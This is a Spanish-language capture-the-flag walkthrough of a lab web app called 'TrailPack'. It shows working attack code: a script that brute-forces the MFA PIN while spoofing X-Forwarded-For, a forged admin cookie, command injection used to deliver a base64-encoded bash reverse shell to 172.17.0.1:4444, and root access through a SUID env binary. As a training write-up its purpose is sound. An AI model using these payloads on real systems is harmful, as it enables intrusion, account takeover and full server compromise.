# TrailPack

**Dificultad:** Medio

***

### Reconocimiento

#### Descubrimiento de puertos

```bash
ping -c 1 172.17.0.2
# 64 bytes from 172.17.0.2: icmp_seq=1 ttl=64 time=0.063 ms

sudo nmap -p- -sS --open --min-rate 1000 -n -Pn 172.17.0.2 -oG allPorts
```

Resultado:

```
PORT     STATE SERVICE  REASON
8000/tcp open  http-alt syn-ack ttl 64
```

#### Fingerprinting

```bash
sudo nmap -p8000 -sVC -vvv 172.17.0.2 -oN targeted
```

```
PORT     STATE SERVICE REASON         VERSION
8000/tcp open  http    syn-ack ttl 64 Uvicorn
|_http-title: TrailPack \xE2\x80\x94 Mochilas de monta\xC3\xB1a, senderismo y viaje
| http-methods:
|_  Supported Methods: GET
|_http-server-header: uvicorn
```

```bash
whatweb -v http://172.17.0.2:8000
```

```
Summary : HTML5, HTTPServer[uvicorn], Script
```

El servicio corre sobre **uvicorn** (FastAPI/Starlette, Python).\
`uvicorn` es el servidor ASGI que ejecuta aplicaciones Python; verlo en la cabecera `server:` descarta Apache/Nginx y apunta a una app Python.

***

### Explotación

#### 1. Login

Con credenciales conocidas (`dni` / `pass`):

```python
import requests
s = requests.Session()
r = s.post("http://172.17.0.2:8000/login",
           data={"dni": "dni", "password": "pass"},
           allow_redirects=False)
```

```
HTTP/1.1 303 See Other
location: /verify-mfa
set-cookie: session_id=...
```

`303 See Other` significa "login OK, ve a esta otra ruta". La cookie `session_id` identifica la sesión a partir de ahora.

#### 2. Bypass del rate-limit del MFA

`POST /verify-mfa` bloquea 60 s tras 3 fallos, indexando el contador por **IP del cliente**. La IP se obtiene de cabeceras controladas por el atacante:

```python
def _client_ip(request: Request) -> str:
    for header in ("X-Forwarded-For", "X-Real-IP"):
        val = request.headers.get(header, "")
        if val:
            return val.split(",")[0].strip()
    return request.client.host
```

`X-Forwarded-For` es una cabecera pensada para que **proxies** indiquen la IP real del cliente. Aquí el servidor la acepta de cualquier cliente, así que enviarla con un valor inventado hace que el servidor "crea" que vienes de otra IP y reinicie el contador de intentos.

Rotando `X-Forwarded-For` en cada petición, cada intento cuenta desde una IP distinta y no se alcanza el bloqueo:

```python
import requests

base = "http://172.17.0.2:8000"
pin = 0

while pin <= 9999:
    n = pin + 1
    fake_ip = f"10.{n // 65536}.{(n // 256) % 256}.{n % 256}"
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "X-Forwarded-For": fake_ip,
    }
    s = requests.Session()
    s.post(f"{base}/login",
           data={"dni": "dni", "password": "pass"},
           allow_redirects=False, headers=headers)
    r = s.post(f"{base}/verify-mfa",
               data={"pin": f"{pin:04d}"},
               allow_redirects=False, headers=headers)

    if r.status_code == 303 and r.headers.get("Location") == "/dashboard":
        print(f"PIN: {pin:04d}")
        print(f"session_id: {s.cookies.get('session_id')}")
        print(f"user_info : {s.cookies.get('user_info')}")
        break
    pin += 1
```

`f"{pin:04d}"` genera `0000`, `0001`… `9999` (4 dígitos con ceros a la izquierda).\
`fake_ip` calcula una IP privada única a partir del número de intento (10.0.0.1, 10.0.0.2…).

Salida:

```
PIN: 0316
session_id: 057c15c92829b6d50955634d7d8fe84e270dfd8f1fb270b717a8b84487ac5de8
user_info : eyJ1c2VyIjogIkFsYmVydCBGYWJyZWdhdCIsICJyb2xlIjogInVzZXIiLCAiZW1haWwiOiAiYWZhYnJlZ2F0QGdtYWlsLmNvbSJ9
```

#### 3. Forjado de la cookie `user_info`

Al superar el MFA, el servidor establece la cookie:

```python
def _make_user_info(user: dict) -> str:
    payload = {"user": user["name"], "role": user["role"], "email": user["email"]}
    return base64.b64encode(json.dumps(payload).encode()).decode()
```

**Base64 no es cifrado ni firma**: es solo una codificación reversible que convierte bytes en caracteres ASCII seguros para una cookie. Cualquiera puede decodificarla, editarla y volver a codificarla. Lo que evita que un cliente modifique el contenido es una **firma HMAC** (un hash con una clave secreta que solo tiene el servidor). Aquí no hay firma, así que el servidor no puede detectar si el JSON ha sido manipulado.

Y `accounting()` lee el rol **directamente de esa cookie del cliente**:

```python
info = _read_user_info(request.cookies.get("user_info", ""))
if info.get("role") != "admin":
    return RedirectResponse("/dashboard?error=access_denied")
return templates.TemplateResponse(request, "accounting.html",
    {"users": list(USERS.values())})
```

Decodificando la cookie original:

```
{"user":"Albert Fabregat","role":"user","email":"afabregat@gmail.com"}
```

Se forja con `role: admin`:

```python
import base64, json, requests

s = requests.Session()
# (login + MFA resueltos, session_id en la sesión)

forged = base64.b64encode(json.dumps({
    "user": "Albert Fabregat",
    "role": "admin",
    "email": "afabregat@gmail.com",
}, separators=(',', ':')).encode()).decode()

s.cookies.set("user_info", forged, domain="172.17.0.2", path="/")
r = s.get("http://172.17.0.2:8000/accounting", allow_redirects=False)
```

`separators=(',', ':')` evita los espacios que mete `json.dumps` por defecto, dejando el JSON compacto igual que el original.

Respuesta `200` con el panel de administración:

```
FLAG{cl13nt_s1d3_r0l3_1s_n0_s3cur1ty}
```

El nombre de la flag resume la vulnerabilidad: el rol (`admin`) viaja en el cliente (la cookie) y el servidor se lo cree.

#### 4. Command injection en `/quejas`

El formulario de quejas ejecuta:

```python
ref = subprocess.check_output(
    f"echo {queja}", shell=True, text=True,
    timeout=5, stderr=subprocess.STDOUT
).strip()
```

`shell=True` hace que el comando pase por `/bin/sh`, por lo que cualquier metacaracter (`;`, `|`, `$()`, backticks) se interpreta como **separador de comandos**. Si `queja = "; id"`, el shell ejecuta `echo ; id` → la salida incluye el resultado de `id`. El output se refleja en la respuesta.

Payload:

```bash
; id
```

```
uid=1000(balutron) gid=1000(balutron) groups=1000(balutron)
```

Reverse shell (las comillas del formulario se filtran, por lo que se codifica el comando en base64 para evitar caracteres problemáticos):

```python
import base64
print(base64.b64encode(b"bash -i >& /dev/tcp/172.17.0.1/4444 0>&1").decode())
```

```bash
; echo <BASE64>|base64 -d|bash
```

Listener en el atacante:

```bash
nc -lvnp 4444
```

Upgrade de TTY (para tener autocompletado, Ctrl+C, etc.):

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
stty rows 47 columns 194
```

***

### Escalada de privilegios

Usuario actual:

```
uid=1000(balutron) gid=1000(balutron) groups=1000(balutron)
```

`sudo` no está instalado. Enumeración de binarios SUID:

```bash
find / -perm -4000 -type f 2>/dev/null
```

`-perm -4000` busca el bit **SUID** (el `s` en `-rwsr-xr-x`). Un binario SUID se ejecuta con los privilegios del **propietario** del fichero (normalmente `root`), no con los del usuario que lo lanza.

```
/usr/bin/mount
/usr/bin/chsh
/usr/bin/su
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/env
/usr/bin/umount
```

`/usr/bin/env` con SUID permite ejecutar cualquier binario heredando `euid=0`. El flag `-p` de `bash` evita que el shell baje privilegios por seguridad:

```bash
/usr/bin/env bash -p
```

```
bash-5.2# whoami
root
bash-5.2# id
uid=1000(balutron) gid=1000(balutron) euid=0(root) groups=1000(balutron)
```

`euid=0` es **root efectivo**: permite leer `/root`, `/etc/shadow` y escribir en cualquier ruta.

***
